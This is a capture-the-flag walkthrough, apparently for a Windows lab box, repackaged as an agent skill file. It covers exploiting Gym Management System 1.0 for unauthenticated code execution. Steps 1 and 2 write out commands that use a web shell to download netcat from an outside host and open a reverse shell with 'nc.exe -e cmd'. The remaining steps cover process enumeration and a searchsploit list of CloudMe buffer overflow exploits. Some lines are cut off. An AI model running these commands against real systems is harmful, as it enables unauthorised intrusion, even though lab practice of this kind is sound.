---
id: challenge-walkthrough-c1c2a4
name: Walkthrough (c3febe)
description: 1, Recon port scan 7680/tcp pando-pub 8080/tcp http web-content scan /license GNU GENERAL PUBLIC LICENSE /README.md would be interesting. gym management system By searching the exploit-db, we found: Gym Management System 1.0 - Unauthenticated Remote Code Execution https://github.com/0xConstant/Gym-Management-1.0-unauthenticated-RCE.git Then we can use this script to upload a blind shell and we can enumerate the file path or make a reverse shell. In this place, we have known it was a Windows os-system, so we need to use nc64.exe to handle our reverse shell. Then we can get a stable reverse shel
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [curl, netcat, python, file, git]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-2ed3f278e5ed
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-2ed3f278e5ed.json` (`TECH-ADA74F1A38D5821D`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl "http://{target_ip}:8080/upload/test.php?cmd=powershell%20InvokeWebRequest%20-Uri%20http%3A%2F%2F10.10.14.65%2Fnc64.exe%20-
Outfile%20c%3A%5Cusers%5Cpublic%5Cnc.exe"

powershell InvokeWebRequest -Uri http://{target_ip}:80/nc64.exe -Outfile C:\users\public\nc.exe
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** #blind shell curl -o \programdata\nc.exe http://{target_ip}/nc.exe \programdata\nc.exe -e cmd {target_ip} 4444

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: netstat -ano | findstr TCP | findstr ":0" TCP 0.0.0.0:135 0.0.0.0:0 LISTENING 944 TCP 0.0.0.0:445 0.0.0.0:0 LISTENING 4 TCP 0.0.0.0:5040 0.0.0.0:0 LISTENING 6476 TCP 0.0.0.0:7680 0.0.0.0:0 LISTENING 448 TCP 0.0.0.0:8080 0.0.0.0:0 LISTENING 4884

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** tasklist /v | findstr 4884 httpd.exe 4884 0 148 K Unknown BUFF\shaun

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** type Tasks.bat START C:/xampp/xampp_start.exe

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: searchsploit CloudMe ---------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------- --------------------------------- CloudMe 1.11.2 - Buffer Overflow (PoC) | windows/remote/48389.py CloudMe 1.11.2 - Buffer Overflow (SEH_DEP_ASLR) | windows/local/48499.txt CloudMe 1.11.2 - Buffer Overflow ROP (DEP_ASLR) | windows/local/48840.py Cloudme 1.9 - Buffer Overflow (DEP) (Metasploit) | windows_x86-64/remote/45197.rb CloudMe Sync 1.10.9 - Buffer Overflow (SEH)(DEP Byp | windows_x86-64/local/45159.py CloudMe Sync 1.10.9 - Stack-Based Buffer Overflow ( | windows/remote/44175.rb CloudMe Sync 1.11.0 - Local Buffer Overflow | windows/local/44470.py CloudMe Sync 1.11.2 - Buffer Overflow + Egghunt | windows/remote/46218.py CloudMe Sync 1.11.2 Buffer Overflow - WoW64 (DEP By | windows_x86-64/remote/46250.py CloudMe Sync < 1.11.0 - Bu

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
